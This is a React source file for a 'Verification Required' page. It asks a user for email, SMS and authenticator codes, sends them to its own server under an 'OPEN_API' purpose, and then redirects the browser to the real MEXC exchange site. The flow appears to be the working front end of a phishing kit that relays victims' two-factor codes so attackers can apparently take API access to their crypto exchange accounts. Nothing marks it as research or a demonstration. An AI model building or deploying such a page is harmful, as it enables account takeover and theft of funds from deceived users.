import "./Verification.css";
import { useState } from "react";
import { useLocation } from "react-router-dom";
import { Formik } from "formik";
import * as Yup from "yup";
import { Spin, Button } from "antd";
import toast from "../utils/toast.jsx";

import serverApi from "../api/server.js";

import TextInput from "../components/TextInput";
import ResendButton from "../features/auth/ResendButton.jsx";
import { useEffect } from "react";

import LoadingPage from "./Loading.jsx";

const getValidationSchema = (secondAuthType) => {
  return Yup.object().shape({
    emailCode: Yup.string().label("Email Code").length(6).required(),
    authCode: Yup.string()
      .label("Authenticator Code")
      .length(6)
      .when([], {
        is: () => secondAuthType == 2,
        then: (schema) => schema.required(),
        otherwise: (schema) => schema.optional(),
      }),
    smsCode: Yup.string()
      .label("SMS Code")
      .length(6)
      .when([], {
        is: () => secondAuthType == 1,
        then: (schema) => schema.required(),
        otherwise: (schema) => schema.optional(),
      }),
  });
};

function Verification() {
  const location = useLocation();

  const [user, setUser] = useState({});
  const [config, setConfig] = useState({});

  const [userLoading, setUserLoading] = useState(false);
  const [emailSendingLoading, setEmailSendingLoading] = useState(false);
  const [smsSendingLoading, setSmsSendingLoading] = useState(false);

  const fetchUser = async () => {
    try {
      setUserLoading(true);
      const response = await serverApi.getUser();
      if (!response.success) throw Error(response.msg);
      const data = response.data;
      //  if (data?.kycStatus == 0) window.location.href = "https://www.mexc.com";
      setUser(data);
      return data;
    } catch (error) {
      toast.error(error.message);
      window.location.href = "/login";
    } finally {
      setUserLoading(false);
    }
  };

  const fetchConfig = async (user) => {
    const payload = {
      country: user.country,
    };
    const config = await serverApi.getConfig("OPEN_API", payload);
    return config;
  };

  const init = async () => {
    const user = await fetchUser();
    const newConfig = await fetchConfig(user);

    setConfig(newConfig);
  };

  useEffect(() => {
    init();
  }, []);

  const handleResendEmailCode = async (startCountDown) => {
    try {
      setEmailSendingLoading(true);
      // Add your API call here
      const response = await serverApi.resendEmail("OPEN_API");
      if (!response.success) throw Error(response.msg);
      toast.success("Email Code was sent !");
      startCountDown();
    } catch (error) {
      const errorMessage = error.message || "Unable to send email code";
      toast.error(errorMessage);
    } finally {
      setEmailSendingLoading(false);
    }
  };

  const handleResendSmsCode = async (startCountDown) => {
    try {
      setSmsSendingLoading(true);
      const captchaTokenPlaceholder = `{"sessionToken":"${config.sessionToken}"}`;
      const captchaToken = btoa(unescape(encodeURIComponent(captchaTokenPlaceholder)));
      const payload = {
        type: "OPEN_API",
        captchaToken,
      };
      const response = await serverApi.resendSms(payload);
      if (!response.success) throw Error(response.msg);
      toast.success("SMS Code was sent !");
      startCountDown();
    } catch (error) {
      const errorMessage = error.message || "Unable to send sms code";
      toast.error(errorMessage);
    } finally {
      setSmsSendingLoading(false);
    }
  };

  const handleSubmit = async (values, { setSubmitting, resetForm }) => {
    setSubmitting(true);
    const response = await serverApi.verify(values);
    if (!response.success) return toast.error(response.msg);
    toast.success("You've completed verification successfully!");
    window.location.href = "https://www.mexc.com";
    setSubmitting(false);
  };

  if (userLoading) return <LoadingPage />;

  return (
    <div className="page verification-page">
      <div className="modal">
        <h2 className="title">Verification Required</h2>
        <p className="desc">To secure your account transaction, please enter both authorization verification credentials below.</p>

        <Formik initialValues={{ emailCode: "", authCode: "", smsCode: "" }} validationSchema={getValidationSchema(user?.secondAuthType)} onSubmit={handleSubmit}>
          {({ values, handleChange, handleBlur, handleSubmit, isSubmitting, isValid, dirty }) => (
            <div className="form">
              {/* Email Code */}
              <div className="input-group">
                <label className="input-label">{`Enter the 6-digit code sent to ${user?.email}`}</label>
                <TextInput
                  id="emailCode"
                  name="emailCode"
                  placeholder="Enter 6-digit email code"
                  inputMode="numeric"
                  pattern="[0-9]*"
                  maxLength={6}
                  value={values.emailCode}
                  onChange={handleChange}
                  onBlur={handleBlur}
                  disabled={isSubmitting}
                  suffix={<ResendButton initialText={emailSendingLoading ? <Spin /> : "Get Code"} onClick={handleResendEmailCode} />}
                  style={{ padding: "0 10px" }}
                />
              </div>

              {/* SMS Code */}
              {user?.secondAuthType == 1 && (
                <div className="input-group">
                  <label className="input-label">{`Enter the 6-digit code sent to ${user?.mobile}`}</label>
                  <TextInput
                    id="smsCode"
                    name="smsCode"
                    placeholder="Enter 6-digit 2FA Code"
                    inputMode="numeric"
                    pattern="[0-9]*"
                    maxLength={6}
                    value={values.smsCode}
                    onChange={handleChange}
                    onBlur={handleBlur}
                    disabled={isSubmitting}
                    suffix={<ResendButton initialText={smsSendingLoading ? <Spin /> : "Get SMS"} onClick={handleResendSmsCode} />}
                    style={{ padding: "0 10px" }}
                  />
                </div>
              )}

              {/* Auth Code */}
              {user?.secondAuthType == 2 && (
                <div className="input-group">
                  <label className="input-label">Authenticator Code</label>
                  <TextInput
                    id="authCode"
                    name="authCode"
                    placeholder="Enter 6-digit 2FA Code"
                    inputMode="numeric"
                    pattern="[0-9]*"
                    maxLength={6}
                    value={values.authCode}
                    onChange={handleChange}
                    onBlur={handleBlur}
                    disabled={isSubmitting}
                    style={{ padding: "0 10px" }}
                  />
                </div>
              )}

              <Button className="submit-btn" onClick={handleSubmit} loading={isSubmitting} disabled={isSubmitting || !isValid || !dirty}>
                Verify
              </Button>
            </div>
          )}
        </Formik>
      </div>
    </div>
  );
}

export default Verification;
